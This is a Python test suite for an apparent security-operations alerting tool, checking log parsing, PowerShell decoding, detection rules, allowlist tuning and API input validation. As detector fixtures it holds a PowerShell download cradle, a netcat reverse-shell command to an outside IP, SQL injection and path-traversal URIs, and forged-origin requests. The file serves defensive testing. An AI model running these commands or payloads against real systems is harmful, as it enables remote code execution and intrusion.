"""Automated test suite for AegisSOC-L1."""

from __future__ import annotations

import base64
import json
import shutil
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

from server import create_server
from soc.app import AegisSOCApp
from soc.enrichment import decode_encoded_powershell, enrich_alert_context
from soc.parsers import parse_raw_line

PROJECT_ROOT = Path(__file__).resolve().parent.parent


def _copy_project_configs(tmp_dir: Path) -> Path:
    for sub in ("rules", "data", "config", "ui"):
        shutil.copytree(PROJECT_ROOT / sub, tmp_dir / sub)
    # Remove any copied sqlite db so tests start clean
    db_file = tmp_dir / "data" / "soc.db"
    if db_file.exists():
        db_file.unlink()
    return tmp_dir


class TestParsersAndEnrichment(unittest.TestCase):
    def test_parse_nginx_and_ssh_lines(self) -> None:
        nginx_line = '103.145.13.77 - - [08/Dec/2026:12:00:00 +0000] "GET /api/users?id=1 HTTP/1.1" 200 512 "-" "sqlmap/1.8"'
        ev = parse_raw_line(nginx_line)
        self.assertIsNotNone(ev)
        self.assertEqual(ev["logsource"], "nginx_access")
        self.assertEqual(ev["status_code"], 200)
        self.assertEqual(ev["src_ip"], "103.145.13.77")

        ssh_line = "2026-12-08T12:01:00+00:00 BASTION-01 sshd[101]: Failed password for root from 185.220.101.42 port 4444 ssh2"
        ev2 = parse_raw_line(ssh_line)
        self.assertIsNotNone(ev2)
        self.assertEqual(ev2["event_type"], "ssh_login_failed")
        self.assertEqual(ev2["user"], "root")

    def test_decode_powershell_base64(self) -> None:
        import base64

        cmd = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-telemetry.xyz/stage2.ps1')"
        b64 = base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")
        decoded = decode_encoded_powershell(f"powershell.exe -NoP -W Hidden -Enc {b64}")
        self.assertEqual(decoded, cmd)


class TestSOCAppAndTuning(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.work_dir = _copy_project_configs(Path(self._tmp.name))
        self.app = AegisSOCApp(self.work_dir)
        self.sim_res = self.app.run_simulation(reset=True)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def test_simulation_detects_all_attack_and_fp_rules(self) -> None:
        self.assertGreaterEqual(self.sim_res["ingested_events"], 100)
        alerts = self.app.storage.list_alerts()
        rule_ids = {a["rule_id"] for a in alerts}
        expected_rules = {
            "SIG-WIN-001",
            "SIG-WIN-002",
            "SIG-WIN-003",
            "SIG-LIN-001",
            "SIG-LIN-002",
            "SIG-LIN-003",
            "SIG-WEB-001",
            "SIG-WEB-002",
            "SIG-EML-001",
        }
        self.assertTrue(expected_rules.issubset(rule_ids), f"Missing rules: {expected_rules - rule_ids}")

        # Verify malicious PowerShell was decoded and enriched
        win_ps_alerts = [a for a in alerts if a["rule_id"] == "SIG-WIN-001" and a["user"] == "j.miller"]
        self.assertEqual(len(win_ps_alerts), 1)
        self.assertIn("cdn-update-telemetry.xyz", win_ps_alerts[0]["enrichment"]["decoded_powershell"][0])
        self.assertGreaterEqual(win_ps_alerts[0]["enrichment"]["risk_score"], 75)

    def test_allowlist_tuning_suppresses_only_authorized_noise(self) -> None:
        before_count = len(self.app.storage.list_alerts())
        self.app.toggle_allowlist("AL-001", True)
        self.app.toggle_allowlist("AL-002", True)
        after_alerts = self.app.storage.list_alerts()

        self.assertEqual(before_count - len(after_alerts), 2)
        # Ensure real malicious PowerShell & gobuster scan remain active
        self.assertTrue(any(a["rule_id"] == "SIG-WIN-001" and a["user"] == "j.miller" for a in after_alerts))
        self.assertTrue(any(a["rule_id"] == "SIG-WEB-002" and a["src_ip"] == "103.145.13.77" for a in after_alerts))

        metrics = self.app.storage.get_metrics()
        self.assertEqual(metrics["suppressed_alerts"], 2)
        self.assertGreater(metrics["tuning_reduction_pct"], 0)


class TestHTTPServerAPI(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.work_dir = _copy_project_configs(Path(self._tmp.name))
        self.server = create_server("127.0.0.1", 0, base_dir=self.work_dir)
        self.port = self.server.server_address[1]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def tearDown(self) -> None:
        self.server.shutdown()
        self.server.server_close()
        self._tmp.cleanup()

    def _req(self, path: str, method: str = "GET", body: dict | None = None) -> tuple[int, str]:
        data = json.dumps(body).encode("utf-8") if body is not None else None
        req = urllib.request.Request(
            f"http://127.0.0.1:{self.port}{path}",
            data=data,
            method=method,
            headers={"Content-Type": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                return resp.status, resp.read().decode("utf-8")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8")

    def test_end_to_end_triage_ingest_and_report(self) -> None:
        status, health_raw = self._req("/api/health")
        self.assertEqual(status, 200)
        self.assertEqual(json.loads(health_raw)["status"], "ok")

        _, alerts_raw = self._req("/api/alerts")
        alerts = json.loads(alerts_raw)["alerts"]
        self.assertGreater(len(alerts), 5)

        target_uid = alerts[0]["alert_uid"]
        _, updated_raw = self._req(
            f"/api/alerts/{target_uid}",
            method="PATCH",
            body={
                "status": "Escalated to L2",
                "verdict": "True Positive",
                "analyst_notes": "Verified malicious IOC hit in Threat Intel.",
                "checklist": [True, True],
            },
        )
        updated = json.loads(updated_raw)
        self.assertEqual(updated["status"], "Escalated to L2")

        _, report_md = self._req(f"/api/alerts/{target_uid}/report")
        self.assertIn(f"# SOC L1 Incident Investigation Report — {target_uid}", report_md)
        self.assertIn("Verified malicious IOC hit in Threat Intel.", report_md)

        _, ingest_raw = self._req(
            "/api/ingest",
            method="POST",
            body={
                "raw_logs": "2026-12-08T18:00:00+00:00 WEB-PROD-01 auditd[9991]: USER=www-data SRC=45.155.205.91 CMD=nc -e /bin/bash 45.155.205.91 9001"
            },
        )
        ingest_res = json.loads(ingest_raw)
        self.assertEqual(ingest_res["ingested_events"], 1)
        self.assertEqual(ingest_res["inserted"], 1)  # a NEW alert must actually fire
        _, alerts_raw2 = self._req("/api/alerts")
        self.assertTrue(any(a["rule_id"] == "SIG-LIN-002" for a in json.loads(alerts_raw2)["alerts"]))

    def test_bad_input_returns_4xx_not_dropped_connection(self) -> None:
        self.assertEqual(self._req("/api/events?limit=abc")[0], 400)
        code, _ = self._req("/api/ingest", "POST", {"raw_logs": "{not json"})
        self.assertEqual(code, 200)  # malformed JSON line becomes an 'unparsed' event, no crash
        _, alerts_raw = self._req("/api/alerts")
        uid = json.loads(alerts_raw)["alerts"][0]["alert_uid"]
        self.assertEqual(self._req(f"/api/alerts/{uid}", "PATCH", {"status": "<img onerror=x>"})[0], 400)
        self.assertEqual(self._req(f"/api/alerts/{uid}", "PATCH", {"checklist": "nope"})[0], 400)
        req = urllib.request.Request(
            f"http://127.0.0.1:{self.port}/api/alerts/{uid}", data=b"[1,2]", method="PATCH",
            headers={"Content-Type": "application/json"},
        )
        with self.assertRaises(urllib.error.HTTPError) as cm:
            urllib.request.urlopen(req, timeout=5)
        self.assertEqual(cm.exception.code, 400)
        self.assertEqual(self._req("/api/allowlists", "POST", {"value": "x", "field": "password", "reason": "r"})[0], 400)

    def test_csrf_and_cross_origin_writes_are_blocked(self) -> None:
        body = json.dumps({"value": "185.220.101.42", "rule_id": "*", "field": "src_ip", "reason": "evil"}).encode()
        # a cross-site HTML form can only send text/plain
        req = urllib.request.Request(f"http://127.0.0.1:{self.port}/api/allowlists", data=body, method="POST",
                                     headers={"Content-Type": "text/plain"})
        with self.assertRaises(urllib.error.HTTPError) as cm:
            urllib.request.urlopen(req, timeout=5)
        self.assertEqual(cm.exception.code, 400)
        req = urllib.request.Request(f"http://127.0.0.1:{self.port}/api/allowlists", data=body, method="POST",
                                     headers={"Content-Type": "application/json", "Origin": "http://evil.example"})
        with self.assertRaises(urllib.error.HTTPError) as cm:
            urllib.request.urlopen(req, timeout=5)
        self.assertEqual(cm.exception.code, 403)
        req = urllib.request.Request(f"http://127.0.0.1:{self.port}/api/health", headers={"Host": "attacker.example"})
        with self.assertRaises(urllib.error.HTTPError) as cm:  # DNS-rebinding style
            urllib.request.urlopen(req, timeout=5)
        self.assertEqual(cm.exception.code, 403)


def _b64(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


class TestFixedAuditFindings(unittest.TestCase):
    """Regression tests for issues found in the project audit."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.app = AegisSOCApp(_copy_project_configs(Path(self._tmp.name)))
        self.app.run_simulation(reset=True)
        self.now = datetime.now(timezone.utc)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _iso(self, off: int = 0) -> str:
        return (self.now + timedelta(seconds=off)).isoformat()

    def _new_rules(self, blob: str) -> set[str]:
        before = {a["alert_uid"] for a in self.app.storage.list_alerts()}
        self.app.ingest_raw_logs(blob)
        return {a["rule_id"] for a in self.app.storage.list_alerts() if a["alert_uid"] not in before}

    def _ps_event(self, cmd: str, **extra) -> str:
        ev = {"timestamp": self._iso(), "logsource": "windows_sysmon", "event_type": "process_create",
              "host": "H1", "user": "u", "process_name": "powershell.exe", "command_line": cmd}
        ev.update(extra)
        return json.dumps(ev)

    def test_critical_rules_are_not_scored_low(self) -> None:
        by_rule = {a["rule_id"]: a for a in self.app.storage.list_alerts() if a["user"] != "svc_sccm"}
        self.assertGreaterEqual(by_rule["SIG-WIN-002"]["enrichment"]["risk_score"], 75)
        self.assertGreaterEqual(by_rule["SIG-LIN-001"]["enrichment"]["risk_score"], 75)

    def test_powershell_encoded_flag_abbreviations_detected(self) -> None:
        for flag in ("-enc", "-ec", "-e", "-EncodedCom", "-EncodedCommand"):
            app = AegisSOCApp(_copy_project_configs(Path(tempfile.mkdtemp())))
            ev = self._ps_event(f"powershell.exe {flag} {_b64('whoami /all')}")
            app.ingest_raw_logs(ev)
            self.assertIn("SIG-WIN-001", {a["rule_id"] for a in app.storage.list_alerts()}, flag)
        # -ExecutionPolicy must NOT be mistaken for an encoded-command flag
        app = AegisSOCApp(_copy_project_configs(Path(tempfile.mkdtemp())))
        app.ingest_raw_logs(self._ps_event("powershell.exe -ExecutionPolicy Bypass -File a.ps1"))
        self.assertEqual(app.storage.list_alerts(), [])

    def test_web_attack_encoding_evasions_detected(self) -> None:
        stamp = self.now.strftime("%d/%b/%Y:%H:%M:%S +0000")
        for uri in ("/x?id=1/**/union/**/select/**/1", "/x?u=admin%27%20or%20%271%27=%271",
                    "/d?f=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/x?id=1%3BDROP%20TABLE%20users",
                    "/d?f=%252e%252e%252f%252e%252e%252fx"):
            line = f'1.2.3.4 - - [{stamp}] "GET {uri} HTTP/1.1" 200 500 "-" "x"'
            self.assertIn("SIG-WEB-001", self._new_rules(line), uri)
        benign = f'1.2.3.4 - - [{stamp}] "GET /pricing?plan=union HTTP/1.1" 200 500 "-" "x"'
        self.assertNotIn("SIG-WEB-001", self._new_rules(benign))

    def test_real_syslog_format_is_parsed_and_detected(self) -> None:
        ev = parse_raw_line("Dec  8 12:00:00 bastion sshd[1234]: Failed password for root from 1.2.3.4 port 22 ssh2")
        self.assertEqual(ev["event_type"], "ssh_login_failed")
        ev = parse_raw_line("Dec  8 12:00:00 bastion sudo:   deploy : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/bin/bash")
        self.assertEqual(ev["event_type"], "sudo_event")

    def test_duplicate_ingestion_does_not_create_false_alerts(self) -> None:
        lines = "\n".join(
            f'9.9.9.9 - - [{(self.now + timedelta(seconds=i)).strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /p{i} HTTP/1.1" 404 1 "-" "x"'
            for i in range(4)
        )
        self.assertNotIn("SIG-WEB-002", self._new_rules(lines))
        res = self.app.ingest_raw_logs(lines)
        self.assertEqual(res["ingested_events"], 0)
        self.assertEqual(res["duplicates_skipped"], 4)
        self.assertNotIn("SIG-WEB-002", {a["rule_id"] for a in self.app.storage.list_alerts() if a["src_ip"] == "9.9.9.9"})

    def test_allowlist_requires_all_events_to_match(self) -> None:
        self.app.add_allowlist({"name": "x", "rule_id": "SIG-LIN-001", "field": "user", "value": "deploy", "reason": "t"})
        self.assertTrue(any(a["rule_id"] == "SIG-LIN-001" for a in self.app.storage.list_alerts()))

    def test_svc_sccm_allowlist_cannot_hide_a_download_cradle(self) -> None:
        cradle = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-telemetry.xyz/stage2.ps1')"
        self.app.ingest_raw_logs(self._ps_event(
            f"powershell.exe -enc {_b64(cradle)}", host="IT-ADMIN-01", src_ip="10.10.1.99",
            user="svc_sccm", parent_process="CcmExec.exe"))
        self.app.toggle_allowlist("AL-001", True)
        visible = [a for a in self.app.storage.list_alerts() if a["rule_id"] == "SIG-WIN-001"]
        self.assertTrue(any("cdn-update-telemetry.xyz" in " ".join(a["enrichment"]["decoded_powershell"]) for a in visible))
        # ...and the genuine SCCM inventory run is still suppressed
        self.assertFalse(any("Get-CimInstance" in " ".join(a["enrichment"]["decoded_powershell"]) for a in visible))

    def test_fp_hint_is_not_applied_to_malicious_activity(self) -> None:
        cradle = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-telemetry.xyz/stage2.ps1')"
        ev = {"host": "IT-ADMIN-01", "src_ip": "10.10.1.99", "user": "svc_sccm", "parent_process": "CcmExec.exe",
              "command_line": f"powershell.exe -enc {_b64(cradle)}"}
        res = enrich_alert_context([ev], self.app.engine.threat_intel, severity="high")
        self.assertEqual(res["fp_hints"], [])
        self.assertGreaterEqual(res["risk_score"], 75)

    def test_documentation_ranges_are_not_labelled_rfc1918(self) -> None:
        res = enrich_alert_context([{"src_ip": "198.51.100.12"}, {"src_ip": "10.99.99.99"}], self.app.engine.threat_intel)
        cats = {i["indicator"]: i["category"] for i in res["ips"]}
        self.assertEqual(cats["198.51.100.12"], "Unclassified External IP")
        self.assertEqual(cats["10.99.99.99"], "RFC1918 Private IP")


if __name__ == "__main__":
    unittest.main()
